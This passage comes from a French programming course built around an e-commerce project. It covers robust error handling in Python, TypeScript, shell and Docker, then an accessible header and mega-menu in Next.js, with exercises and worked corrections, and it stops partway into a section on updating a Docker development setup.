a. Dans ce journal, quelle est la cause première, et quelle commande lancez-vous ?
   ```
   TypeError: fetch failed
     [cause]: Error: connect ECONNREFUSED 172.18.0.4:8000
   ```
b. Réécrivez en TypeScript ce code Python, en gardant l'erreur d'origine :
   ```python
   try:
       reponse = client.get(url)
   except httpx.ConnectError as e:
       raise ErreurApi(503, f"API injoignable : {url}") from e
   ```
c. Pourquoi `if (Date.now() - dernier < 60_000) return;` fonctionne dans un script Node.js ordinaire, mais pas dans un composant serveur prérendu de Next.js ?

<details><summary>Correction de l'exercice a</summary>

`ECONNREFUSED 172.18.0.4:8000` : l'adresse existe (le conteneur tourne, il a une IP), mais **rien n'écoute** sur le port 8000. L'API démarre encore ou s'est arrêtée en erreur. Commandes : `docker compose ps` (état et santé), puis `docker compose logs backend` pour lire pourquoi elle ne démarre pas.
</details>

<details><summary>Correction de l'exercice b</summary>

```ts
let reponse: Response;
try {
  reponse = await fetch(url);
} catch (erreur) {
  throw new ErreurApi(503, `API injoignable : ${url}`, { cause: erreur });
}
```

`{ cause: erreur }` joue le rôle de `from e` : l'erreur d'origine reste accessible (`erreur.cause`) et Node.js l'affiche sous `[cause]`. Le constructeur d'`ErreurApi` doit transmettre `options` à `super(message, options)`.
</details>

<details><summary>Correction de l'exercice c</summary>

Avec les Cache Components, Next.js peut **prérendre** un composant et garder le résultat. Une valeur qui dépend de l'heure serait calculée une fois puis figée dans la page en cache, ce qui serait faux à la visite suivante. Next.js refuse donc `Date.now()` pendant le prérendu (« unstable value »). Dans un script ordinaire, chaque exécution relit l'horloge : aucun problème. La solution retenue ne dépend pas de l'heure : une variable `catalogueEnPanne` (vrai / faux) qu'on bascule au premier échec et à la première réussite.
</details>

## 11. Le shell : `trap … EXIT`

Les scripts de sauvegarde (leçon 6) appliquaient déjà le principe :

```sh
# sauvegarde/scripts/sauvegarder.sh (extrait)
set -eu                                  # arrêt à la première erreur…
travail=$(mktemp -d)
trap 'rm -rf "$travail"' EXIT            # exécuté à la sortie du script, quelle qu'en soit la raison
pg_dump --format=custom --file "$travail/base.dump" || echec "pg_dump"
                                         # …et le dossier temporaire est quand même effacé
```

`trap COMMANDE EXIT` est le `finally` du shell. `set -e` arrête le script à la première commande en échec ; sans le `trap`, le dossier temporaire, qui contient une copie **en clair** de la base, resterait sur le disque.

## 12. Le tableau de synthèse

| Langage, outil | « Quoi qu'il arrive » | Ressource gérée automatiquement |
|---|---|---|
| Java | `finally` | `try (Ressource r = …) { }` |
| Python | `finally` | `with`, `@contextmanager`, `@asynccontextmanager` |
| FastAPI | `try/finally` autour du `yield` d'une dépendance | `lifespan` de l'application |
| SQLAlchemy | événements `after_commit`, `after_transaction_end` | `with Session() as s:`, `with s.begin():` |
| TypeScript | `finally` | (`using`, proposé, pas encore utilisé ici) |
| Next.js | `error.tsx`, `global-error.tsx` | corps de réponse : lire ou `body.cancel()` |
| Shell | `trap … EXIT` | — |
| Docker | `exec` : le programme reçoit SIGTERM | `stop_grace_period` |

Et les réflexes, à appliquer à chaque nouvelle fonctionnalité :
1. Ce que j'ouvre, je le ferme avec `with` ou `finally`, **pas** avec un `close()` en fin de fonction.
2. J'attrape la classe d'exception la **plus précise**.
3. Un `except` qui ne relance pas **écrit au journal**.
4. L'utilisateur voit un message utile (métier) ou générique **avec une référence** (bug), jamais une pile d'appels.
5. Ligne en base + fichier sur disque : la **base fait foi**.
6. Deux opérations séparées peuvent être coupées par une panne : atomique, ou auto-réparateur.
7. Chaque `fetch` a un **délai**, chaque corps est **lu ou libéré**, `redirect()` reste **hors** des `try`.
8. J'écris le test du **chemin d'erreur**, pas seulement celui du succès.

## Exercices de l'intermède 8

1. **Prédire.** Qu'affiche ce programme, et que renvoie `f()` ?
   ```python
   def f():
       try:
           print("A")
           return "try"
       finally:
           print("B")
   print(f())
   ```
   Et si l'on ajoute `return "finally"` dans le `finally` ?
2. **Traduire.** Réécrivez en Python, avec `with`, ce code Java qui lit la première ligne d'un fichier et l'enregistre en base :
   ```java
   try (BufferedReader r = Files.newBufferedReader(p);
        Connection c = pool.getConnection()) {
       enregistrer(c, r.readLine());
   }
   ```
   Dans quel ordre les deux ressources sont-elles fermées ?
3. **Trouver les fautes.** Ce code a trois problèmes de robustesse. Lesquels ?
   ```python
   def importer_tarifs(chemin, db):
       f = open(chemin)
       try:
           for ligne in f:
               db.add(Tarif.depuis_csv(ligne))
           db.commit()
       except Exception:
           pass
       f.close()
   ```
4. **Écrire un gestionnaire de contexte.** Avec `@contextmanager`, écrivez `transaction(db)` : il donne la session au bloc, valide si le bloc réussit, annule et **relance** si le bloc lève une exception. Que se passe-t-il si vous oubliez le `try` autour du `yield` ?
5. **Fichiers et transactions.** Pour la suppression d'une photo de produit, remplissez le tableau : état de la ligne en base et du fichier sur disque, (a) avec l'ancien code (`unlink` avant `commit`) et (b) avec `effacer_apres_commit`, quand le `commit` **réussit** puis quand il **échoue**.
6. **La course Redis.** Avec l'ancien limiteur (`EXPIRE` seulement quand le compteur vaut 1), décrivez une suite d'événements qui bloque une adresse IP pour toujours. Puis expliquez pourquoi `EXPIRE … NX` à chaque appel ne **prolonge** pas la fenêtre d'un visiteur actif.
7. **Côté Next.js.** Trouvez les deux problèmes de cette action, puis corrigez-la :
   ```ts
   export async function archiver(id: number) {
     try {
       const reponse = await fetch(`${API}/api/admin/produits/${id}`, { method: "DELETE" });
       if (reponse.ok) redirect("/admin/produits");
       return { erreur: await messageErreur(reponse) };
     } catch {
       return { erreur: "API injoignable" };
     }
   }
   ```
8. **Enquête.** Un collègue ajoute `journal.warning(...)` dans un service et écrit un test avec `caplog`. Le test passe quand on le lance seul, et échoue quand on lance toute la suite. Quelle piste explorer en premier ?
9. **Docker.** Un conteneur met toujours 10 secondes à s'arrêter, et sa commande est `CMD ["sh", "-c", "python preparer.py && gunicorn app:app"]`. Expliquez pourquoi et corrigez.
10. **Référence d'incident.** Pourquoi la référence a-t-elle 8 caractères ? Calculez la probabilité que deux incidents d'une même journée aient la même référence si l'API en produit 100 ce jour-là (paradoxe des anniversaires : p ≈ n² / 2N).

<details><summary>Correction de l'exercice 1</summary>

```
A
B
try
```

Le `return "try"` est mis en attente, `finally` affiche `B`, puis la fonction renvoie `"try"`, que `print` affiche.

Avec `return "finally"` dans le `finally`, la fonction renvoie `"finally"` : le `return` du `finally` **écrase** celui du `try`. Pire, si le `try` avait levé une exception, elle aurait disparu sans trace. C'est pour cela que Python 3.14 émet un `SyntaxWarning` (PEP 765) : on ne met jamais de `return` dans un `finally`.
</details>

<details><summary>Correction de l'exercice 2</summary>

```python
with open(p) as r, SessionLocal() as db:
    enregistrer(db, r.readline())
```

Comme en Java, les ressources sont fermées dans l'ordre **inverse** de leur ouverture : la session d'abord, le fichier ensuite. C'est logique : la seconde ressource peut dépendre de la première, jamais l'inverse.

Pour un nombre de ressources connu seulement à l'exécution (une liste de fichiers), `contextlib.ExitStack` permet d'en empiler autant qu'il faut.
</details>

<details><summary>Correction de l'exercice 3</summary>

1. **`except Exception: pass`** avale tout : une ligne CSV mal formée, une base coupée, une faute de frappe dans `depuis_csv`. L'import « réussit » sans rien importer, et personne ne le sait.
2. **Pas de `rollback`** : après une erreur, la session reste dans une transaction en échec. Selon l'appelant, la suite des opérations échoue avec `PendingRollbackError`.
3. **`f.close()` hors du `finally`** : ici il est appelé même après une erreur, mais seulement **grâce** au `pass`. Le jour où quelqu'un remplace `pass` par `raise`, le fichier ne sera plus fermé.

```python
def importer_tarifs(chemin, db):
    with open(chemin, encoding="utf-8") as f:
        try:
            for numero, ligne in enumerate(f, start=1):
                db.add(Tarif.depuis_csv(ligne))
            db.commit()
        except ValueError as erreur:
            db.rollback()
            raise ErreurImport(f"Ligne {numero} invalide : {erreur}") from erreur
        except Exception:
            db.rollback()
            raise
```
</details>

<details><summary>Correction de l'exercice 4</summary>

```python
from contextlib import contextmanager

@contextmanager
def transaction(db):
    try:
        yield db
    except BaseException:
        db.rollback()
        raise
    else:
        db.commit()

with transaction(db) as s:
    s.add(produit)
```

Sans le `try` autour du `yield` : l'exception du bloc est relancée **au `yield`** et remonte immédiatement. Le `rollback()` n'est jamais appelé, et le `commit()` non plus, ce qui est heureux.

Un détail : si `commit()` lui-même échoue (dans le `else`), l'exception remonte sans `rollback()`. La session doit alors être annulée par l'appelant, ou fermée : c'est ce que fait `get_db` dans son `finally`.

SQLAlchemy fournit déjà ce gestionnaire : `with db.begin():` valide à la sortie, ou annule si une exception sort du bloc.
</details>

<details><summary>Correction de l'exercice 5</summary>

| | `commit` réussit | `commit` échoue |
|---|---|---|
| (a) ancien code | ligne supprimée, fichier supprimé ✓ | **ligne toujours là, fichier effacé** ✗ : la boutique affiche une photo cassée |
| (b) `effacer_apres_commit` | ligne supprimée, fichier supprimé ✓ | ligne toujours là, fichier toujours là ✓ |

Avec (b), le seul cas imparfait est une coupure **entre** le commit et l'effacement : un fichier de trop, sans aucune donnée perdue.
</details>

<details><summary>Correction de l'exercice 6</summary>

1. Première requête de l'adresse : `INCR` crée la clé à 1.
2. Le processus de l'API est arrêté (déploiement, plantage), ou la connexion à Redis est coupée, **avant** `EXPIRE`.
3. La clé vaut 1, sans expiration. Chaque requête suivante l'augmente ; au 11ᵉ essai de connexion, l'adresse est refusée, et elle le restera tant que personne n'efface la clé à la main.

Avec `EXPIRE cle 900 NX` à chaque appel :
- si la clé **a déjà** une expiration (cas normal), `NX` fait que la commande ne change rien : la fenêtre se termine 15 minutes après la **première** requête, pas après la dernière ;
- si elle n'en a pas (le cas cassé ci-dessus), l'expiration est posée : la clé disparaîtra dans 15 minutes au plus.
</details>

<details><summary>Correction de l'exercice 7</summary>

1. **`redirect()` dans le `try`** : il lève une exception que le `catch` attrape. Après un archivage **réussi**, l'utilisateur voit « API injoignable ».
2. **Corps jamais lu** sur le succès : la connexion n'est pas rendue au pool. Il manque aussi un délai.

```ts
export async function archiver(id: number) {
  let reponse: Response;
  try {
    reponse = await fetch(`${API}/api/admin/produits/${id}`, {
      method: "DELETE",
      signal: avecDelai(DELAI_API),
    });
  } catch {
    return { erreur: "API injoignable" };     // seule l'erreur RÉSEAU est attrapée
  }
  if (!reponse.ok) return { erreur: await messageErreur(reponse) };
  await libererCorps(reponse);
  redirect("/admin/produits");                // hors du try
}
```

Dans le projet, `apiAdminAction` fait tout cela (jeton, délai, erreur, libération) en une ligne.
</details>

<details><summary>Correction de l'exercice 8</summary>

« Seul, ça passe ; avec les autres, ça casse » signifie qu'un **autre test change un état global** avant celui-ci. Pour les journaux, le suspect habituel est un appel à `logging.config.fileConfig` ou `dictConfig`, qui désactive par défaut les loggers existants. Dans ce projet, c'étaient les migrations Alembic lancées par la fixture de base (`migrations/env.py`), corrigées par `disable_existing_loggers=False`.

Méthode : lancer le test avec un seul autre fichier à la fois (`pytest tests/test_a.py tests/test_mon_test.py`) pour trouver lequel le casse, puis afficher `logging.getLogger("app.core.limiteur").disabled`.
</details>

<details><summary>Correction de l'exercice 9</summary>

Le PID 1 est `sh`, qui ne transmet pas SIGTERM à gunicorn. Docker attend 10 secondes puis envoie SIGKILL : gunicorn ne finit pas ses requêtes et ne ferme rien.

```dockerfile
CMD ["sh", "-c", "python preparer.py && exec gunicorn app:app"]
```

`exec` remplace `sh` par gunicorn, qui devient le PID 1 et reçoit le signal. Autre solution, quand on n'a pas besoin du shell : la forme tableau sans `sh`, `CMD ["gunicorn", "app:app"]`, avec la préparation déplacée ailleurs. Pour vérifier : `time docker compose stop backend` doit prendre moins d'une seconde.
</details>

<details><summary>Correction de l'exercice 10</summary>

8 caractères hexadécimaux = 16⁸ = N ≈ 4,3 milliards de valeurs. Avec n = 100 incidents : p ≈ 100² / (2 × 4,3 × 10⁹) ≈ 1,2 × 10⁻⁶, environ **une chance sur 860 000**. Même avec 10 000 incidents dans la journée (une API très malade), p ≈ 1,2 %. Et la référence se cherche avec l'**heure** approximative donnée par le client, ce qui lève toute ambiguïté restante.

On aurait pu prendre l'UUID entier (32 caractères) : unique en pratique, mais impossible à dicter au téléphone.
</details>

---

# Intermède 9 — Un en-tête et un grand menu accessibles (D-036)

Le fondateur a envoyé une capture d'un grand site marchand : « je veux un en-tête comme ça, adapté à notre style ». Cet intermède suit le chemin complet, de l'image de référence au code en production. Il montre surtout comment construire un **menu qui marche à la souris, au clavier, au toucher et au lecteur d'écran**, en laissant le navigateur faire le maximum.

## 1. D'abord des maquettes, pas du code

Avant d'écrire l'en-tête « pour de vrai », on a créé une **page temporaire** (`app/maquette-en-tete/`) qui utilise les vrais composants, la vraie charte et les vraies catégories, puis on l'a capturée avec Playwright sur ordinateur et téléphone. Le fondateur a validé les images ; la page a été supprimée **avant** le commit.

Pourquoi pas un outil de dessin ? Parce qu'une maquette dans le navigateur montre **les vraies contraintes** : longueur réelle des noms (« Ordinateurs portables » sur 390 px), polices, couleurs exactes. La première version a d'ailleurs révélé trois défauts invisibles sur un dessin : un texte d'exemple tronqué sur téléphone, un onglet moins large que la colonne qu'il ouvre, des liens mal espacés.

> **À retenir.** Une maquette se valide vite et coûte peu ; un en-tête refait après coup touche toutes les pages.

## 2. Adapter, pas copier

La référence ouvrait son menu **au survol**. On ne l'a pas repris :

| Survol (référence) | Clic (EM2D) |
|---|---|
| S'ouvre quand la souris passe vers la recherche, sans le vouloir | S'ouvre quand on le demande |
| N'existe pas au toucher (pas de survol sur un téléphone) | Même geste partout |
| Inaccessible au clavier sans code en plus | Un `<button>` s'active avec Entrée et Espace, sans rien écrire |

Le survol garde un rôle, **à l'intérieur** du menu ouvert : passer sur « Réseaux » affiche ses sous-catégories. Et le **focus clavier** fait la même chose (`onMouseEnter` **et** `onFocus`), sinon un utilisateur du clavier ne verrait jamais que le premier rayon.

On n'a pas non plus repris la photo publicitaire de droite : il faudrait produire et changer des visuels. L'encart aux couleurs du rayon ne demande aucun entretien.

## 3. Le motif « disclosure » (bouton + panneau)

Les *ARIA Authoring Practices* (le guide du W3C) décrivent plusieurs motifs de menu. Le plus simple, et celui qui convient à une navigation de site, est la **disclosure** : un bouton qui montre ou cache un panneau.

```tsx
const [ouvert, setOuvert] = useState(false);
const idPanneau = useId();          // identifiant unique, stable entre serveur et client

<button aria-expanded={ouvert} aria-controls={idPanneau} onClick={() => setOuvert(!ouvert)}>
  Tous nos produits
</button>
<div id={idPanneau} hidden={!ouvert}>…liens…</div>
```

- `aria-expanded` : le lecteur d'écran annonce « Tous nos produits, bouton, **réduit** » puis « **développé** ».
- `aria-controls` : relie le bouton au panneau qu'il commande.
- `hidden` : le panneau fermé est **vraiment** absent (ni affiché, ni lu, ni atteignable au Tab). Un panneau caché par `opacity: 0` resterait dans l'ordre du Tab : le clavier se perdrait dans des liens invisibles.
- `useId()` plutôt qu'un identifiant écrit à la main : deux menus sur la même page ne se marchent pas dessus, et l'identifiant est le même au rendu serveur et à l'hydratation.

> **Pourquoi pas `role="menu"` ?** Ce rôle-là est fait pour les menus d'**application** (Fichier, Édition…) : il impose les flèches du clavier, pas le Tab, et le lecteur d'écran annonce des « éléments de menu » au lieu de liens. Pour une navigation de site, ce serait plus de code pour une expérience moins familière.

## 4. `useEffect` et son nettoyage : le `finally` de React

Fermer avec Échap et au clic en dehors demande d'écouter **tout le document**, pas seulement le menu :

```tsx
useEffect(() => {
  if (!ouvert) return;                       // menu fermé : rien à écouter
  function touche(e: KeyboardEvent) {
    if (e.key === "Escape") { setOuvert(false); bouton.current?.focus(); }
  }
  function clicDehors(e: PointerEvent) {
    if (!conteneur.current?.contains(e.target as Node)) setOuvert(false);
  }
  document.addEventListener("keydown", touche);
  document.addEventListener("pointerdown", clicDehors);
  return () => {                             // ← nettoyage
    document.removeEventListener("keydown", touche);
    document.removeEventListener("pointerdown", clicDehors);
  };
}, [ouvert]);
```

La fonction renvoyée par l'effet est le **nettoyage**. React l'appelle **avant de relancer l'effet** (quand `ouvert` change) et **quand le composant disparaît**. C'est exactement l'idée du `finally` de l'intermède 8 : ce qu'on a ouvert (ici des écouteurs) est rendu, quoi qu'il arrive. Sans nettoyage, chaque ouverture ajouterait deux écouteurs de plus : au dixième clic, Échap appellerait dix fois `setOuvert`.

Trois détails :
- **Rendre le focus au bouton** après Échap : sinon le focus reste sur un lien maintenant caché, et le prochain Tab repart… du début de la page.
- **`pointerdown` plutôt que `click`** : il couvre souris, doigt et stylet, et part avant que le clic ne fasse autre chose.
- **`contains`** travaille sur l'arbre du DOM, pas sur l'affichage : il fonctionne même si le conteneur a `display: contents` (voir §6).

## 5. Sur téléphone : le `<dialog>` natif

Sur un petit écran, un tiroir qui recouvre la page est une **fenêtre modale**. Écrire une modale accessible à la main est long et fragile : il faut piéger le focus (Tab ne doit pas sortir), fermer avec Échap, rendre le reste de la page inerte, rendre le focus à la fermeture. Depuis 2022, tous les navigateurs le font **pour nous** :

```tsx
const tiroir = useRef<HTMLDialogElement>(null);

<button onClick={() => tiroir.current?.showModal()} aria-haspopup="dialog">☰</button>
<dialog ref={tiroir} aria-label="Tous nos produits" className="backdrop:bg-brun/60">…</dialog>
```

| Besoin | Écrit à la main | Avec `showModal()` |
|---|---|---|
| Focus piégé dans le tiroir | écouter Tab, calculer le premier et le dernier élément | automatique |
| Échap ferme | écouteur `keydown` | automatique |
| Page derrière inerte (clic, lecteur d'écran) | `aria-hidden` sur tout le reste, ou `inert` | automatique |
| Focus rendu au bouton | le mémoriser, le rendre | automatique |
| Fond assombri | une `div` en plus | pseudo-élément `::backdrop` (variante Tailwind `backdrop:`) |

Attention, `showModal()` et non `show()` : `show()` ouvre une fenêtre **non modale**, sans piège à focus ni fond.

Deux compléments écrits par nous :
- **Clic sur le fond.** Le `::backdrop` fait partie du `<dialog>` : un clic dessus a pour cible le `dialog` lui-même. D'où `if (e.target === e.currentTarget) fermer()`.
- **Bloquer le défilement** de la page derrière : une règle CSS, sans JavaScript.
  ```css
  html:has(dialog[open]:modal) { overflow: hidden; }
  ```
  `:has()` est le « sélecteur parent » : « le `html` qui **contient** une fenêtre modale ouverte ».

## 6. L'accordéon sans JavaScript : `<details name>`

Dans le tiroir, chaque rayon s'ouvre et se ferme : c'est un `<details>`, qui fonctionne sans une ligne de JavaScript, au clavier compris. Depuis 2024, l'attribut **`name`** groupe plusieurs `<details>` : en ouvrir un referme les autres, comme des boutons radio.

```html
<details name="rayons" open><summary>Informatique</summary>…</details>
<details name="rayons"><summary>Réseaux</summary>…</details>
```

Tailwind permet de styler selon l'état : la classe `group` sur `<details>` et `group-open:rotate-180` sur le chevron le font tourner quand le rayon est ouvert. `[&::-webkit-details-marker]:hidden` et `list-none` retirent le petit triangle par défaut, remplacé par notre icône.

Quant à `display: contents` (§4) : le panneau du grand menu est en `position: absolute` et doit faire **toute la largeur de l'en-tête**. Or il est dans un `<li>`. Avec `display: contents`, le conteneur du bouton et du panneau ne crée **aucune boîte** : le panneau se place par rapport à l'ancêtre positionné suivant, l'en-tête (`relative`). Le conteneur existe toujours dans le DOM, ce qui permet `ref` et `contains`.

## 7. Serveur ou client ? Couper au bon endroit

| Fichier | Où il tourne | Pourquoi |
|---|---|---|
| `lib/menu.ts` | serveur seulement (`import "server-only"`) | appelle l'API, en cache |
| `lib/navigation.ts` | les deux | types et constantes, rien de secret |
| `menu-produits.tsx`, `tiroir-produits.tsx` | client (`"use client"`) | état, écouteurs, `showModal()` |
| `layout.tsx` | serveur | lit le menu, le passe aux composants clients |

Le serveur prépare des **données simples** (noms, slugs) et les passe en props : elles sont **sérialisées** dans la page. On ne passe donc que le nécessaire, pas les produits entiers avec leurs descriptions.

**Le piège rencontré.** Le formulaire de contact (client) et sa page (serveur) avaient tous deux besoin de `sujetValide()`. Première idée : l'exporter depuis `formulaire-contact.tsx`, qui commence par `"use client"`. Erreur : pour le serveur, ce qu'exporte un fichier client n'est **qu'une référence** vers du code qui tournera dans le navigateur. On peut la passer en JSX (`<FormulaireContact />`), pas l'**appeler**. La fonction a donc déménagé dans `contact/sujets.ts`, un fichier ordinaire que les deux importent.

> **Règle.** Un fichier `"use client"` n'exporte que des composants. Les fonctions utilitaires partagées vont dans un fichier sans directive.

## 8. Deux appels au lieu de dix, et un plan B

Le menu montre, pour chaque sous-catégorie, ses 3 produits les plus récents. Version naïve : un appel à l'API par sous-catégorie, soit 10 requêtes. Version retenue :

```ts
const [categories, produits] = await Promise.all([
  lireCategoriesSiPossible(),                                   // 1 appel
  rechercherProduitsSiPossible({ tri: "recents", taille: 100 }), // 1 appel
]);
// puis on range chaque produit dans sa sous-catégorie (Map), 3 au plus
```

- `Promise.all` lance les deux appels **en même temps** : la durée est celle du plus lent, pas leur somme.
- Une `Map<slug, produits[]>` range les produits en **un seul passage** sur la liste (complexité linéaire), au lieu de filtrer la liste entière pour chaque sous-catégorie.
- Le compromis est écrit dans D-036 : avec un très grand catalogue, une sous-catégorie sans produit parmi les 100 plus récents n'affichera que son nom.

**Plan B.** Si l'API ne répond pas, `lireMenu()` renvoie `null`, les composants reçoivent `[]` et affichent un simple lien vers `/boutique`. Le même rendu sert de **fallback** à `<Suspense>` pendant le chargement : l'en-tête est toujours là, même incomplet.

## 9. Un seul en-tête, deux comportements : les points de rupture

| Largeur | Barre de navigation | « Tous nos produits » |
|---|---|---|
| < 1024 px (téléphone, tablette) | masquée (`hidden lg:block`) | bouton ☰ → tiroir |
| ≥ 1024 px (ordinateur) | visible, 6 entrées | onglet → grand menu |

Pourquoi 1024 et pas 768 ? On a **mesuré** : à 820 px (tablette), l'onglet de 256 px et les 5 liens en majuscules ne tiennent pas sur une ligne. Le point de rupture se choisit d'après le **contenu**, pas d'après une liste d'appareils.

Les deux composants sont dans la page, chacun masqué à l'autre taille : le tiroir a `lg:hidden`. Aucun JavaScript ne « détecte » l'écran : c'est le CSS qui choisit, sans clignotement au chargement.

## 10. Tester comme un utilisateur

Le parcours vérifié par Playwright (29 vérifications, en développement puis sur la build de production) se lit comme un mode d'emploi :

```js
const bouton = page.getByRole("button", { name: "Tous nos produits" });
await bouton.click();
expect(await bouton.getAttribute("aria-expanded")).toBe("true");
await page.keyboard.press("Escape");
// le focus est-il revenu sur le bouton ?
```

- On cherche les éléments **par leur rôle et leur nom** (`getByRole`), comme un lecteur d'écran : si le test ne trouve pas le bouton, un utilisateur aveugle non plus.
- `exact: true` a été nécessaire : « Ordinateurs portables » trouvait aussi le lien « Voir + : Ordinateurs portables » (texte réservé aux lecteurs d'écran).
- Un échec de test n'est pas toujours un bug : « Stockage » n'était pas visible parce que le menu se **souvenait** du dernier rayon consulté (Réseaux). C'est le bon comportement ; c'est le test qui supposait trop.

## Exercices de l'intermède 9

1. **Lecteur d'écran.** Qu'annonce un lecteur d'écran sur ce bouton, fermé puis ouvert ? Que manque-t-il ?
   ```tsx
   <div onClick={() => setOuvert(!ouvert)} className="cursor-pointer">Tous nos produits</div>
   ```
2. **Fuite d'écouteurs.** On retire le `return () => { … }` de l'effet du §4. Le menu est ouvert et fermé 5 fois. Combien d'écouteurs `keydown` sont attachés au document ? Que se passe-t-il quand on appuie sur Échap ?
3. **Caché, mais pas pour tout le monde.** Le panneau fermé a `className="opacity-0 pointer-events-none"` au lieu de `hidden`. Quels utilisateurs ont un problème, et lequel ?
4. **`show()` ou `showModal()` ?** Un collègue ouvre le tiroir avec `tiroir.current?.show()`. Citez trois différences visibles par l'utilisateur.
5. **Accordéon.** Écrivez en HTML seul une FAQ de trois questions où une seule réponse peut être ouverte à la fois, la première ouverte au chargement.
6. **Frontière.** Ce code échoue à l'exécution. Pourquoi, et comment le corriger ?
   ```tsx
   // formulaire.tsx
   "use client";
   export function formaterPrix(n: number) { return `${n} FCFA`; }
   export function Formulaire() { … }

   // page.tsx (composant serveur)
   import { formaterPrix } from "./formulaire";
   export default function Page() { return <p>{formaterPrix(65000)}</p>; }
   ```
7. **Ranger en un passage.** Écrivez `grouper(produits, max)` qui renvoie une `Map` de `categorie` vers au plus `max` noms, en ne parcourant la liste **qu'une fois**. Quelle est la complexité de la version « un `filter` par catégorie » avec C catégories et P produits ?
8. **Point de rupture.** Le fondateur veut ajouter un 6ᵉ lien rapide, « Marques ». Comment savoir si 1024 px suffit encore ? Proposez deux solutions si ça ne tient plus.

<details><summary>Correction de l'exercice 1</summary>

Une `div` n'a ni rôle ni état : le lecteur d'écran lit « Tous nos produits », comme un texte ordinaire, et rien d'autre. Elle ne reçoit pas non plus le focus au clavier (pas de Tab) et ne réagit ni à Entrée ni à Espace.

Il manque : le rôle (bouton), l'état (`aria-expanded`), le lien avec le panneau (`aria-controls`), le focus et l'activation au clavier. Un `<button type="button">` apporte gratuitement les trois derniers ; on ajoute `aria-expanded` et `aria-controls`. Annonce obtenue : « Tous nos produits, bouton, réduit », puis « développé ».
</details>

<details><summary>Correction de l'exercice 2</summary>

Sans nettoyage, chaque **ouverture** ajoute un écouteur (l'effet ne fait rien quand `ouvert` passe à `false`, grâce au `return` du début). Après 5 ouvertures : **5 écouteurs** `keydown`, plus les 5 `pointerdown`, qui restent même menu fermé.

Échap appelle alors 5 fois `setOuvert(false)` et 5 fois `focus()` : ici c'est sans effet visible, mais chaque écouteur garde en mémoire une ancienne version du composant (fermeture JavaScript). Pire : un clic n'importe où sur la page exécute 5 fois `clicDehors`, pour toujours. C'est une **fuite** : sans symptôme au début, de plus en plus coûteuse ensuite.
</details>

<details><summary>Correction de l'exercice 3</summary>

Pour la souris, rien ne change : le panneau est invisible et ne reçoit pas les clics.

Mais les liens sont toujours **dans la page** :
- au **clavier**, Tab passe par la vingtaine de liens invisibles du menu avant d'atteindre la suite de la page ; le focus disparaît à l'écran ;
- le **lecteur d'écran** lit tout le menu, fermé ou non.

`hidden` (ou `display: none`) retire réellement l'élément de l'affichage, de l'ordre du Tab et de l'arbre d'accessibilité. Si on veut une animation, on garde `hidden` à la fin de l'animation, ou on utilise `inert` sur le panneau fermé.
</details>

<details><summary>Correction de l'exercice 4</summary>

Avec `show()` (fenêtre non modale) :
1. pas de fond assombri (`::backdrop` n'existe que pour une modale) ;
2. Échap ne ferme pas le tiroir ;
3. Tab sort du tiroir et parcourt la page derrière ; la page reste cliquable ;
4. la fenêtre s'affiche dans le flux, pas au-dessus de tout (pas de *top layer*) : un élément en `z-index` élevé peut la recouvrir.

Et notre règle CSS `dialog[open]:modal` ne s'applique pas : la page derrière défile.
</details>

<details><summary>Correction de l'exercice 5</summary>

```html
<details name="faq" open>
  <summary>Faut-il un compte pour commander ?</summary>
  <p>Non, un lien de suivi est donné à la fin de la commande.</p>
</details>
<details name="faq">
  <summary>Quels moyens de paiement ?</summary>
  <p>Espèces à la livraison, Wave, Orange Money, virement, chèque.</p>
</details>
<details name="faq">
  <summary>Où livrez-vous ?</summary>
  <p>À Dakar et dans les régions.</p>
</details>
```

Le même `name` crée le groupe exclusif ; `open` ouvre la première. Aucun JavaScript, et ça fonctionne au clavier (Tab puis Entrée ou Espace sur un `summary`). La page `/aide` utilise des `<details>` **sans** `name` : on peut y ouvrir plusieurs réponses pour les comparer.
</details>

<details><summary>Correction de l'exercice 6</summary>

`formulaire.tsx` commence par `"use client"`. Pour un composant serveur, tout ce que ce fichier exporte devient une **référence client** : on peut la rendre en JSX (`<Formulaire />`), mais pas l'appeler comme une fonction. `formaterPrix(65000)` échoue donc côté serveur.

Correction : déplacer `formaterPrix` dans un fichier sans directive (par exemple `lib/format.ts`), importé par `page.tsx` **et** par `formulaire.tsx`. C'est ce qui a été fait pour `contact/sujets.ts`.
</details>

<details><summary>Correction de l'exercice 7</summary>

```ts
function grouper(produits: { nom: string; categorie: string }[], max: number) {
  const groupes = new Map<string, string[]>();
  for (const p of produits) {
    const liste = groupes.get(p.categorie) ?? [];
    if (liste.length < max) liste.push(p.nom);
    groupes.set(p.categorie, liste);
  }
  return groupes;
}
```

Un seul passage : **O(P)**, chaque accès à la `Map` étant en temps constant en moyenne. Avec un `filter` par catégorie, on parcourt toute la liste C fois : **O(C × P)**. Avec 10 catégories et 100 produits, 1 000 comparaisons au lieu de 100 ; l'écart grandit avec le catalogue. C'est la même idée qu'un `GROUP BY` en SQL, ou qu'un `groupby` de pandas.
</details>

<details><summary>Correction de l'exercice 8</summary>

On **mesure** : on ajoute le lien, on affiche la page à 1024 px (Playwright ou l'outil « appareils » du navigateur) et on vérifie que la barre ne passe pas sur deux lignes et ne déborde pas (`document.documentElement.scrollWidth > innerWidth`).

Si ça ne tient plus :
1. **remonter le point de rupture** à `xl` (1280 px) : les écrans entre 1024 et 1280 px utilisent le tiroir ;
2. **raccourcir** : icônes seules avec le nom en infobulle sous un certain seuil, ou un texte plus court (« Portables ») ;
3. ou **retirer** un lien : 6 entrées, c'est déjà beaucoup ; « Marques » pourrait vivre dans le grand menu.
</details>

---

# Intermède 10 — Mettre à jour son poste sans tout reconstruire (D-038)

Question du fondateur : « À chaque nouveau changement, je dois arrêter, faire un `git pull`, puis `docker compose up -d --build` ? » La réponse courte est **non**. La réponse longue apprend comment Docker, git et les serveurs de développement travaillent ensemble.

## 1. Image, conteneur, volume : qui contient quoi ?

| Élément | Contenu | Quand il change |
|---|---|---|
| **Image** | le système, Python ou Node.js, **les bibliothèques installées** (`pip install`, `npm install`) | quand on la reconstruit (`--build`) |
| **Conteneur** | un processus lancé à partir de l'image, avec ses variables d'environnement | quand on le recrée (`up -d` après un changement de configuration) |
| **Volume lié** (`./backend:/app`) | **ton code**, lu directement sur ton disque | à chaque `git pull`, instantanément |

En développement, le code n'est **pas** dans l'image : le conteneur lit tes fichiers. Et les serveurs surveillent ces fichiers :
- `uvicorn --reload` redémarre l'API quand un `.py` change ;
- `next dev` recharge la page quand un `.tsx` change.

Donc, après un `git pull` qui ne touche que du code, **il n'y a rien à faire**.

## 2. Les quatre cas où il faut agir

| Modifié | Pourquoi le rechargement ne suffit pas | Commande |
